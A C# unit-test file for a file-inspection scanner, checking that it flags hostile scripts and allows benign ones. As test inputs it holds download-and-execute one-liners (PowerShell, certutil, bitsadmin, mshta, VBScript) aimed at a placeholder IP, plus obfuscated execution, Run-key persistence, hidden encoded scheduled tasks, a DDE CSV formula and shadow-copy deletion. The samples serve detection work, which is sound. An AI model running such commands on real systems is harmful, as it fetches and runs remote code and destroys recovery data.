using System.Text;
using Xunit;

namespace FileInspectorX.Tests;

// Inert samples: nothing here runs, and URLs use the 203.0.113.0/24 documentation range.
public class ScriptDetectionTests
{
    [Theory]
    [InlineData("update.ps1", "iwr http://203.0.113.7/p -UseBasicParsing | iex\r\n")]
    [InlineData("update.bat", "@echo off\r\ncertutil -urlcache -split -f http://203.0.113.7/a.exe %TEMP%\\a.exe\r\nstart \"\" %TEMP%\\a.exe\r\n")]
    [InlineData("update2.ps1", "Invoke-WebRequest http://203.0.113.7/p/a.exe -OutFile $env:TEMP\\a.exe\r\n(New-Object -ComObject 'WScript.Shell').Run(\"$env:TEMP\\a.exe\")\r\n")]
    [InlineData("update3.bat", "@echo off\r\ncertutil -urlcache -split -f http://203.0.113.7/a.exe delete.exe\r\nstart \"\" delete.exe\r\n")]
    [InlineData("fetch.cmd", "@echo off\r\nbitsadmin /transfer j /download /priority high http://203.0.113.7/p/a.exe %PUBLIC%\\a.exe\r\n%PUBLIC%\\a.exe\r\n")]
    [InlineData("update.vbs", "Set x = CreateObject(\"MSXML2.XMLHTTP\")\r\nx.Open \"GET\", \"http://203.0.113.7/a.exe\", False\r\nx.Send\r\nSet st = CreateObject(\"ADODB.Stream\")\r\nst.SaveToFile \"C:\\Users\\Public\\a.exe\", 2\r\nCreateObject(\"WScript.Shell\").Run \"C:\\Users\\Public\\a.exe\"\r\n")]
    public void Inspect_ScriptThatDownloadsAndRuns_IsNotAllowed(string name, string content)
    {
        var assessment = InspectText(name, content).Assessment!;

        Assert.Contains("Script.DownloadExecute", assessment.Codes);
        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_BatchRunningDownloadToQuotedPath_IsDownloadExecute()
    {
        var analysis = InspectText("fetch.cmd", "@echo off\r\nbitsadmin /transfer j /download http://203.0.113.7/p/a.exe \"C:\\Public Files\\a.exe\"\r\n\"C:\\Public Files\\a.exe\" /quiet\r\n");

        Assert.Contains("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_BatchRunningAnotherFileWithSamePrefix_IsNotDownloadExecute()
    {
        var analysis = InspectText("fetch.cmd", "@echo off\r\nbitsadmin /transfer j /download http://203.0.113.7/p/a.exe %PUBLIC%\\a.exe\r\n%PUBLIC%\\a.exe.old\r\n");

        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_ScriptParsingDownloadedTextWithRegex_IsNotDownloadExecute()
    {
        var analysis = InspectText("check-version.js", "var x = new ActiveXObject(\"MSXML2.XMLHTTP\");\r\nx.open(\"GET\", \"http://203.0.113.7/p/version.txt\", false);\r\nx.send();\r\nvar m = /version=(\\d+)/.exec(x.responseText);\r\nWScript.Echo(m ? m[1] : \"unknown\");\r\n");

        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Theory]
    [InlineData("Windows Registry Editor Version 5.00\r\n\r\n[-HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n")]
    [InlineData("Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"Agent\"=-\r\n")]
    public void Inspect_RegistryFileRemovingAutorun_IsNotPersistence(string content)
    {
        var analysis = InspectText("cleanup.reg", content);

        Assert.DoesNotContain("Script.Persistence", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_RegistryFileAddingAutorun_IsPersistence()
    {
        var analysis = InspectText("agent.reg", "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]\r\n\"Agent\"=\"C:\\\\Users\\\\Public\\\\agent.exe\"\r\n");

        Assert.Contains("Script.Persistence", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_CertutilCacheCleanup_IsNotDownload()
    {
        var analysis = InspectText("cleanup.ps1", "certutil -urlcache * delete\r\nStart-Process -FilePath gpupdate.exe -ArgumentList '/force' -Wait\r\n");

        Assert.DoesNotContain("Script.CertutilDownload", analysis.Assessment!.Codes);
        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment.Codes);
    }

    [Fact]
    public void Inspect_MarkdownDescribingDownloadAndRun_IsNotDownloadExecute()
    {
        var analysis = InspectText("README.markdown", "# Setup\r\n\r\n```\r\ncertutil -urlcache -split -f http://203.0.113.7/agent.msi agent.msi\r\nstart \"\" agent.msi\r\n```\r\n");

        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_ShellObjectUsedOnlyForEnvironment_IsNotDownloadExecute()
    {
        var analysis = InspectText("check-version.js", "var sh = new ActiveXObject(\"WScript.Shell\");\r\nvar temp = sh.ExpandEnvironmentStrings(\"%TEMP%\");\r\nvar x = new ActiveXObject(\"MSXML2.XMLHTTP\");\r\nx.open(\"GET\", \"http://203.0.113.7/p/version.txt\", false);\r\nx.send();\r\nvar m = /version=(\\d+)/.exec(x.responseText);\r\n");

        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Theory]
    [InlineData("loadstring(payload)()")]
    [InlineData("_G.loadstring(payload)()")]
    public void Inspect_LuaLoadstring_IsLuaExec(string call)
    {
        var analysis = InspectText("plugin.lua", "local payload = io.read(\"*a\")\n" + call + "\n");

        Assert.Contains("Script.LuaExec", analysis.Assessment!.Codes);
    }

    [Theory]
    [InlineData("eval(payload)")]
    [InlineData("eval payload")]
    public void Inspect_RubyEval_IsRubyEval(string call)
    {
        var analysis = InspectText("tool.rb", "payload = STDIN.read\n" + call + "\n");

        Assert.Contains("Script.RbEval", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_PowerShellDownloadString_IsNotLabelledLua()
    {
        var analysis = InspectText("get.ps1", "$t = (New-Object Net.WebClient).DownloadString('http://203.0.113.7/p')\r\n");

        Assert.Contains("Script.WebDownload", analysis.Assessment!.Codes);
        Assert.DoesNotContain("Script.LuaExec", analysis.Assessment.Codes);
    }

    [Fact]
    public void Inspect_DocumentationDescribingDownloadAndRun_IsNotDownloadExecute()
    {
        var analysis = InspectText("Module.xml", "<?xml version=\"1.0\"?>\r\n<doc><member name=\"M:Scan\"><summary>Flags scripts that call Invoke-WebRequest and pipe the result to Invoke-Expression, or use Start-Process.</summary></member></doc>\r\n");

        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Theory]
    [InlineData("char-join.ps1", "$c = [char[]](73,69,88) -join ''\r\n& $c ('Write-Host hi')\r\n")]
    [InlineData("reversed.ps1", "$s = 'tsoH-etirW'[-1..-10] -join ''\r\n& $s 'x'\r\n")]
    [InlineData("hello.vbs", "Execute(Chr(77) & Chr(115) & Chr(103) & Chr(66) & Chr(111) & Chr(120) & Chr(32) & Chr(49))\r\n")]
    [InlineData("hello2.vbs", "s = Chr(77) & Chr(115) & Chr(103) & Chr(66) & Chr(111) & Chr(120)\r\nExecuteGlobal s & \" 1\"\r\n")]
    [InlineData("one-line.ps1", "$c = [char[]](73,69,88) -join ''; & $c 'Write-Host hi'\r\n")]
    [InlineData("trimmed.ps1", "$s = [char[]](73,69,88) -join ''\r\n$s = $s.Trim()\r\n& $s 'Write-Host hi'\r\n")]
    [InlineData("build.log", "param([string]$x)\r\n$c = [char[]](73,69,88) -join ''\r\n& $c ('Write-Host hi')\r\n")]
    [InlineData("derived-one-line.ps1", "$a = [char[]](73,69,88) -join ''\r\n$b = $a.Trim(); & $b 'Write-Host hi'\r\n")]
    [InlineData("apostrophe.ps1", "$a = [char[]](119,104,111,97,109,105) -join ''\r\n$b = \"# it's fine`n$a\"\r\niex $b\r\n")]
    [InlineData("block.ps1", "$a = [char[]](119,104,111,97,109,105) -join ''\r\nif ($true) { iex \"$a\" }\r\n")]
    [InlineData("quoted-call.ps1", "$a = [char[]](119,104,111,97,109,105) -join ''\r\n& \"$a\"\r\n")]
    [InlineData("xor.ps1", "$k=0x5A;$b=[Convert]::FromBase64String('ExMT');$d=$b|%{$_ -bxor $k};[Text.Encoding]::ASCII.GetString($d)|iex\r\n")]
    public void Inspect_ScriptThatRunsAnAssembledCommand_IsNotAllowed(string name, string content)
    {
        var assessment = InspectText(name, content).Assessment!;

        Assert.Contains("Script.ObfuscatedExecution", assessment.Codes);
        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Theory]
    [InlineData("reassigned.ps1", "$s = [char[]](65,66,67) -join ''\r\n$s = 'Write-Host'\r\n& $s hi\r\n")]
    [InlineData("label.vbs", "s = Chr(65) & Chr(66) & Chr(67)\r\nx = \"prefix\" & s\r\nWScript.Echo x\r\n")]
    [InlineData("quoted-iex.ps1", "$a = [char[]](73,69,88) -join ''\r\nWrite-Output $a 'iex'\r\n")]
    [InlineData("print.ps1", "$c = 'Write-Output'\r\n$c = & $c ([char[]](65,66,67) -join '')\r\n")]
    [InlineData("comment.ps1", "$s = [char[]](73,69,88) -join ''\r\n$next = 'Write-Host' # $s\r\n& $next hi\r\n")]
    public void Inspect_AssembledStringThatIsNotRun_IsNotObfuscatedExecution(string name, string content)
    {
        var assessment = InspectText(name, content).Assessment!;

        Assert.DoesNotContain("Script.ObfuscatedExecution", assessment.Codes);
    }

    [Fact]
    public void Inspect_ScriptCopyingAssembledStringToManyNames_FinishesQuickly()
    {
        var script = new StringBuilder("$s = [char[]](73,69,88) -join ''\r\n");
        for (int i = 0; i < 40000; i++) script.Append("$v").Append(i).Append("=$s\r\n");
        var timer = System.Diagnostics.Stopwatch.StartNew();

        InspectText("copies.ps1", script.ToString());

        Assert.True(timer.Elapsed < TimeSpan.FromSeconds(20), timer.Elapsed.ToString());
    }

    [Fact]
    public void Inspect_ModuleUsingCharacterArraysAndReverse_IsNotObfuscatedExecution()
    {
        var assessment = InspectText("Loader.psm1", "$name = $Path.TrimStart([char[]]@('\\\\', '/'))\r\n$items = @(Get-ChildItem); [Array]::Reverse($items)\r\n& $Command @Arguments\r\n").Assessment!;

        Assert.DoesNotContain("Script.ObfuscatedExecution", assessment.Codes);
    }

    [Fact]
    public void Inspect_RandomPasswordFromCharacterCodes_IsAllowed()
    {
        var assessment = InspectText("New-Password.ps1", "param([int]$Length = 16)\r\n$chars = [char[]](65..90) + [char[]](97..122)\r\n-join ($chars | Get-Random -Count $Length)\r\n").Assessment!;

        Assert.DoesNotContain("Script.ObfuscatedExecution", assessment.Codes);
        Assert.Equal(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_BatchRunningRemoteHta_IsNotAllowed()
    {
        var assessment = InspectText("open.bat", "@echo off\r\nmshta http://203.0.113.7/p/x.hta\r\n").Assessment!;

        Assert.Contains("Script.MshtaRemote", assessment.Codes);
        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Theory]
    [InlineData("[InternetShortcut]\r\nURL=http://203.0.113.7/p/a.hta\r\n", "Shortcut.DangerousTarget")]
    [InlineData("[InternetShortcut]\r\nURL=file://203.0.113.7/share/setup.exe\r\n", "Shortcut.DangerousTarget")]
    [InlineData("[InternetShortcut]\r\nURL=https://example.com/\r\nIconFile=\\\\203.0.113.7\\share\\icon.ico\r\nIconIndex=0\r\n", "Shortcut.RemoteIcon")]
    public void Inspect_InternetShortcutToProgramOrShare_IsNotAllowed(string content, string code)
    {
        var assessment = InspectText("Open me.url", content).Assessment!;

        Assert.Contains(code, assessment.Codes);
        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_InternetShortcutToWebPage_IsAllowed()
    {
        var assessment = InspectText("Docs.url", "[InternetShortcut]\r\nURL=https://example.com/docs/index.html\r\n").Assessment!;

        Assert.DoesNotContain(assessment.Codes, code => code.StartsWith("Shortcut.", StringComparison.Ordinal));
        Assert.Equal(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_CsvWithCommandFormula_IsNotAllowed()
    {
        var assessment = InspectText("contacts.csv", "Name,Note\r\nAnn,ok\r\nBob,\"=cmd|' /C notepad'!A0\"\r\n").Assessment!;

        Assert.Contains("Csv.DdeFormula", assessment.Codes);
        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_CsvWithFormulaTextInsideQuotedCell_IsNotCommandFormula()
    {
        var assessment = InspectText("notes.csv", "Name,Note\r\nBob,\"text,=cmd|' /C notepad'!A0\"\r\n").Assessment!;

        Assert.DoesNotContain("Csv.DdeFormula", assessment.Codes);
    }

    [Fact]
    public void Inspect_CsvWithArithmeticFormulas_IsAllowed()
    {
        var assessment = InspectText("totals.csv", "Item,Qty,Total\r\nA,2,=B2*3\r\nB,-4,=SUM(B2:B3)\r\n").Assessment!;

        Assert.DoesNotContain("Csv.DdeFormula", assessment.Codes);
        Assert.Equal(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_ScheduledTaskRunningHiddenEncodedPowerShell_IsNotAllowed()
    {
        var assessment = InspectText("Updater.xml", "<?xml version=\"1.0\"?>\r\n<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n<Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>\r\n<Actions Context=\"Author\"><Exec><Command>powershell.exe</Command><Arguments>-W Hidden -Enc SQBFAFgA</Arguments></Exec></Actions>\r\n</Task>\r\n").Assessment!;

        Assert.Contains("Task.ScriptLaunch", assessment.Codes);
        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_ScheduledTaskActionWithId_IsJudged()
    {
        var assessment = InspectText("Updater.xml", "<?xml version=\"1.0\"?>\r\n<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n<Actions Context=\"Author\"><Exec id=\"Action1\"><Command>powershell.exe</Command><Arguments>-W Hidden -Enc SQBFAFgA</Arguments></Exec></Actions>\r\n</Task>\r\n").Assessment!;

        Assert.Contains("Task.ScriptLaunch", assessment.Codes);
    }

    [Fact]
    public void Inspect_ScheduledTaskWithSeparateShellAndProxyActions_IsNotScriptLaunch()
    {
        var assessment = InspectText("Backup.xml", "<?xml version=\"1.0\"?>\r\n<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n<Actions Context=\"Author\"><Exec><Command>cmd.exe</Command><Arguments>/c backup.exe</Arguments></Exec><Exec><Command>backup.exe</Command><Arguments>--proxy https://proxy.example.com</Arguments></Exec></Actions>\r\n</Task>\r\n").Assessment!;

        Assert.DoesNotContain("Task.ScriptLaunch", assessment.Codes);
    }

    [Fact]
    public void Inspect_ScheduledTaskRunningProgram_IsAllowed()
    {
        var assessment = InspectText("Backup.xml", "<?xml version=\"1.0\"?>\r\n<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n<Actions Context=\"Author\"><Exec><Command>C:\\Program Files\\Contoso\\backup.exe</Command><Arguments>--daily</Arguments></Exec></Actions>\r\n</Task>\r\n").Assessment!;

        Assert.DoesNotContain("Task.ScriptLaunch", assessment.Codes);
        Assert.Equal(AssessmentDecision.Allow, assessment.Decision);
    }

    // A log that captured script text opens in a viewer; a program renamed to .txt is still a disguise.
    [Fact]
    public void Inspect_LogContainingScriptText_IsNotDisguised()
    {
        var analysis = InspectText("build.log", "function Get-BuildInfo {\r\n    param([string]$Path)\r\n    $items = Get-ChildItem -Path $Path -Recurse\r\n    foreach ($item in $items) { Write-Output $item.FullName }\r\n}\r\nGet-BuildInfo -Path $PSScriptRoot\r\n");

        Assert.DoesNotContain("Type.DangerousMismatch", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_ProgramNamedAsText_IsDisguised()
    {
        var analysis = InspectBytes("notes.txt", TestHelpers.CreateMinimalPe());

        Assert.Contains("Type.DangerousMismatch", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_ReadmeDescribingDownloadAndRun_IsNotDownloadExecute()
    {
        var analysis = InspectText("README.txt", "Setup\r\n\r\nDownload the agent with:\r\n  certutil -urlcache -split -f http://203.0.113.7/agent.msi agent.msi\r\nThen start it with: start \"\" agent.msi\r\n");

        Assert.DoesNotContain("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    // A quarantine copy carries a storage name; the uploaded name decides whether the type is disguised.
    [Fact]
    public void Inspect_QuarantinedScriptWithDeclaredScriptName_IsNotDisguised()
    {
        var analysis = InspectBytes("0f3c9a.quarantine", Encoding.UTF8.GetBytes("param([string]$Path)\r\nGet-ChildItem -Path $Path -Recurse | Where-Object { $_.Length -gt 1MB } | Select-Object FullName, Length\r\n"), "Get-LargeFiles.ps1");

        Assert.Equal("Get-LargeFiles.ps1", analysis.SourceName);
        Assert.DoesNotContain("Type.DangerousMismatch", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_BatchFileThatLaunchesPowerShell_StaysBatchAndAllowed()
    {
        var analysis = InspectText("Pester.bat", "@echo off\r\nSET DIR=%~dp0%\r\nif '%1'=='/?' goto usage\r\n@PowerShell -NonInteractive -NoProfile -Command \"& Import-Module '%DIR%Pester.psm1'; & { Invoke-Pester -EnableExit }\"\r\ngoto :eof\r\n:usage\r\necho Usage\r\n");

        Assert.Equal("bat", analysis.DetectedExtension);
        Assert.DoesNotContain("Type.DangerousMismatch", analysis.Assessment!.Codes);
        Assert.Equal(AssessmentDecision.Allow, analysis.Assessment.Decision);
    }

    [Fact]
    public void Inspect_PowerShellTypesXmlWithScriptBlocks_StaysXml()
    {
        var analysis = InspectText("types.ps1xml", "<?xml version=\"1.0\" encoding=\"utf-8\"?>\r\n<Types><Type><Name>System.IO.FileInfo</Name><Members><ScriptProperty><Name>Mode</Name><GetScriptBlock>Get-Item $this | Select-Object -ExpandProperty Mode | Write-Output</GetScriptBlock></ScriptProperty></Members></Type></Types>\r\n");

        Assert.Equal("xml", analysis.DetectedExtension);
        Assert.Equal(AssessmentDecision.Allow, analysis.Assessment!.Decision);
    }

    [Fact]
    public void Inspect_ShadowCopyDeletionAlone_Warns()
    {
        var assessment = InspectText("cleanup.cmd", "@echo off\r\nvssadmin delete shadows /all /quiet\r\n").Assessment!;

        Assert.NotEqual(AssessmentDecision.Allow, assessment.Decision);
    }

    [Fact]
    public void Inspect_DotNetProgramHostingPowerShell_IsJudgedByEmbeddedScript()
    {
        var script = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/p')";
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(script));

        var analysis = InspectBytes("UpdateHelper.exe", CreateDotNetPe("System.Management.Automation", encoded));

        Assert.Contains("DotNet.PowerShellHost", analysis.Assessment!.Codes);
        Assert.Contains("Script.DownloadExecute", analysis.Assessment.Codes);
        Assert.Equal(AssessmentDecision.Block, analysis.Assessment.Decision);
    }

    [Fact]
    public void Inspect_DotNetProgramHostingAccentedPowerShell_IsJudgedByEmbeddedScript()
    {
        var script = "# Résumé àéèêëîïôöùûüç àéèêëîïôöùûüç àéèêëîïôöùûüç àéèêëîïôöùûüç àéèêëîïôöùûüç\r\nIEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/p')";
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(script));

        var analysis = InspectBytes("Résumé helper.exe", CreateDotNetPe("System.Management.Automation", encoded));

        Assert.Contains("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Theory]
    [InlineData("iwr http://a|iex")]
    [InlineData("iwr http://ab|iex")]
    [InlineData("iwr http://abc|iex")]
    public void Inspect_DotNetProgramHostingShortEncodedScript_IsJudgedByIt(string script)
    {
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(script));

        var analysis = InspectBytes("UpdateHelper.exe", CreateDotNetPe("System.Management.Automation", encoded));

        Assert.Contains("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    [Fact]
    public void Inspect_LargeDotNetProgramHostingPowerShell_IsJudgedByEmbeddedScript()
    {
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/p')"));
        var bytes = new List<byte>(CreateDotNetPe("Contoso.Core", "Write-Host ready"));
        bytes.AddRange(new byte[9 * 1024 * 1024]);
        bytes.AddRange(Encoding.ASCII.GetBytes("\0System.Management.Automation\0"));
        bytes.AddRange(Encoding.Unicode.GetBytes("\0" + encoded + "\0"));

        var analysis = InspectBytes("UpdateHelper.exe", bytes.ToArray());

        Assert.Contains("DotNet.PowerShellHost", analysis.Assessment!.Codes);
        Assert.Contains("Script.DownloadExecute", analysis.Assessment.Codes);
    }

    [Fact]
    public void Inspect_DotNetProgramHostingPowerShellWithHugeString_StopsAtTextLimit()
    {
        var analysis = InspectBytes("UpdateHelper.exe", CreateDotNetPe("System.Management.Automation", new string('x', 2 * 1024 * 1024)));

        Assert.False(analysis.AnalysisComplete);
        Assert.Contains("pe:powershell-host-scan-limited", analysis.AnalysisIssues ?? Array.Empty<string>());
    }

    // A real #US entry: compressed byte length (0x81 0x01 for 257 bytes), UTF-16 text, then a terminal byte.
    [Fact]
    public void Inspect_DotNetProgramHostingPowerShell_ReadsUserStringWithLengthPrefix()
    {
        var script = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/p')";
        script += new string(' ', 96 - script.Length);
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes(script));
        Assert.Equal(128, encoded.Length);

        var pe = new List<byte>(CreateDotNetPe("System.Management.Automation", "Write-Host ready"));
        pe.AddRange(new byte[] { 0x81, 0x01 });
        pe.AddRange(Encoding.Unicode.GetBytes(encoded));
        pe.Add(0x00);

        var analysis = InspectBytes("UpdateHelper.exe", pe.ToArray());

        Assert.Contains("Script.DownloadExecute", analysis.Assessment!.Codes);
    }

    private static FileAnalysis InspectText(string name, string content) => InspectBytes(name, Encoding.UTF8.GetBytes(content));

    private static FileAnalysis InspectBytes(string name, byte[] content, string? declaredFileName = null)
    {
        var directory = Directory.CreateDirectory(Path.Combine(Path.GetTempPath(), "FileInspectorX-" + Guid.NewGuid().ToString("N")));
        try
        {
            var path = Path.Combine(directory.FullName, name);
            File.WriteAllBytes(path, content);
            return FileInspector.Inspect(path, new FileInspector.DetectionOptions
            {
                DeclaredFileName = declaredFileName,
                Settings = InspectionSettings.CaptureDefaults() with { AssessmentWarnThreshold = 40, AssessmentBlockThreshold = 70 }
            });
        }
        finally
        {
            try { directory.Delete(true); } catch { }
        }
    }

    // A minimal PE32 marked as managed (CLR data directory set), followed by an ASCII assembly reference
    // and a UTF-16 user string, the way a compiled PowerShell wrapper stores them.
    private static byte[] CreateDotNetPe(string assemblyReference, string userString)
    {
        var pe = TestHelpers.CreateMinimalPe();
        BitConverter.GetBytes(16u).CopyTo(pe, 0x98 + 0x5C);      // NumberOfRvaAndSizes
        BitConverter.GetBytes(0x2000u).CopyTo(pe, 0x98 + 0x60 + 14 * 8);     // CLR header RVA
        BitConverter.GetBytes(0x48u).CopyTo(pe, 0x98 + 0x60 + 14 * 8 + 4);   // CLR header size
        var bytes = new List<byte>(pe);
        bytes.AddRange(Encoding.ASCII.GetBytes("\0" + assemblyReference + "\0"));
        bytes.AddRange(Encoding.Unicode.GetBytes("\0" + userString + "\0"));
        return bytes.ToArray();
    }
}
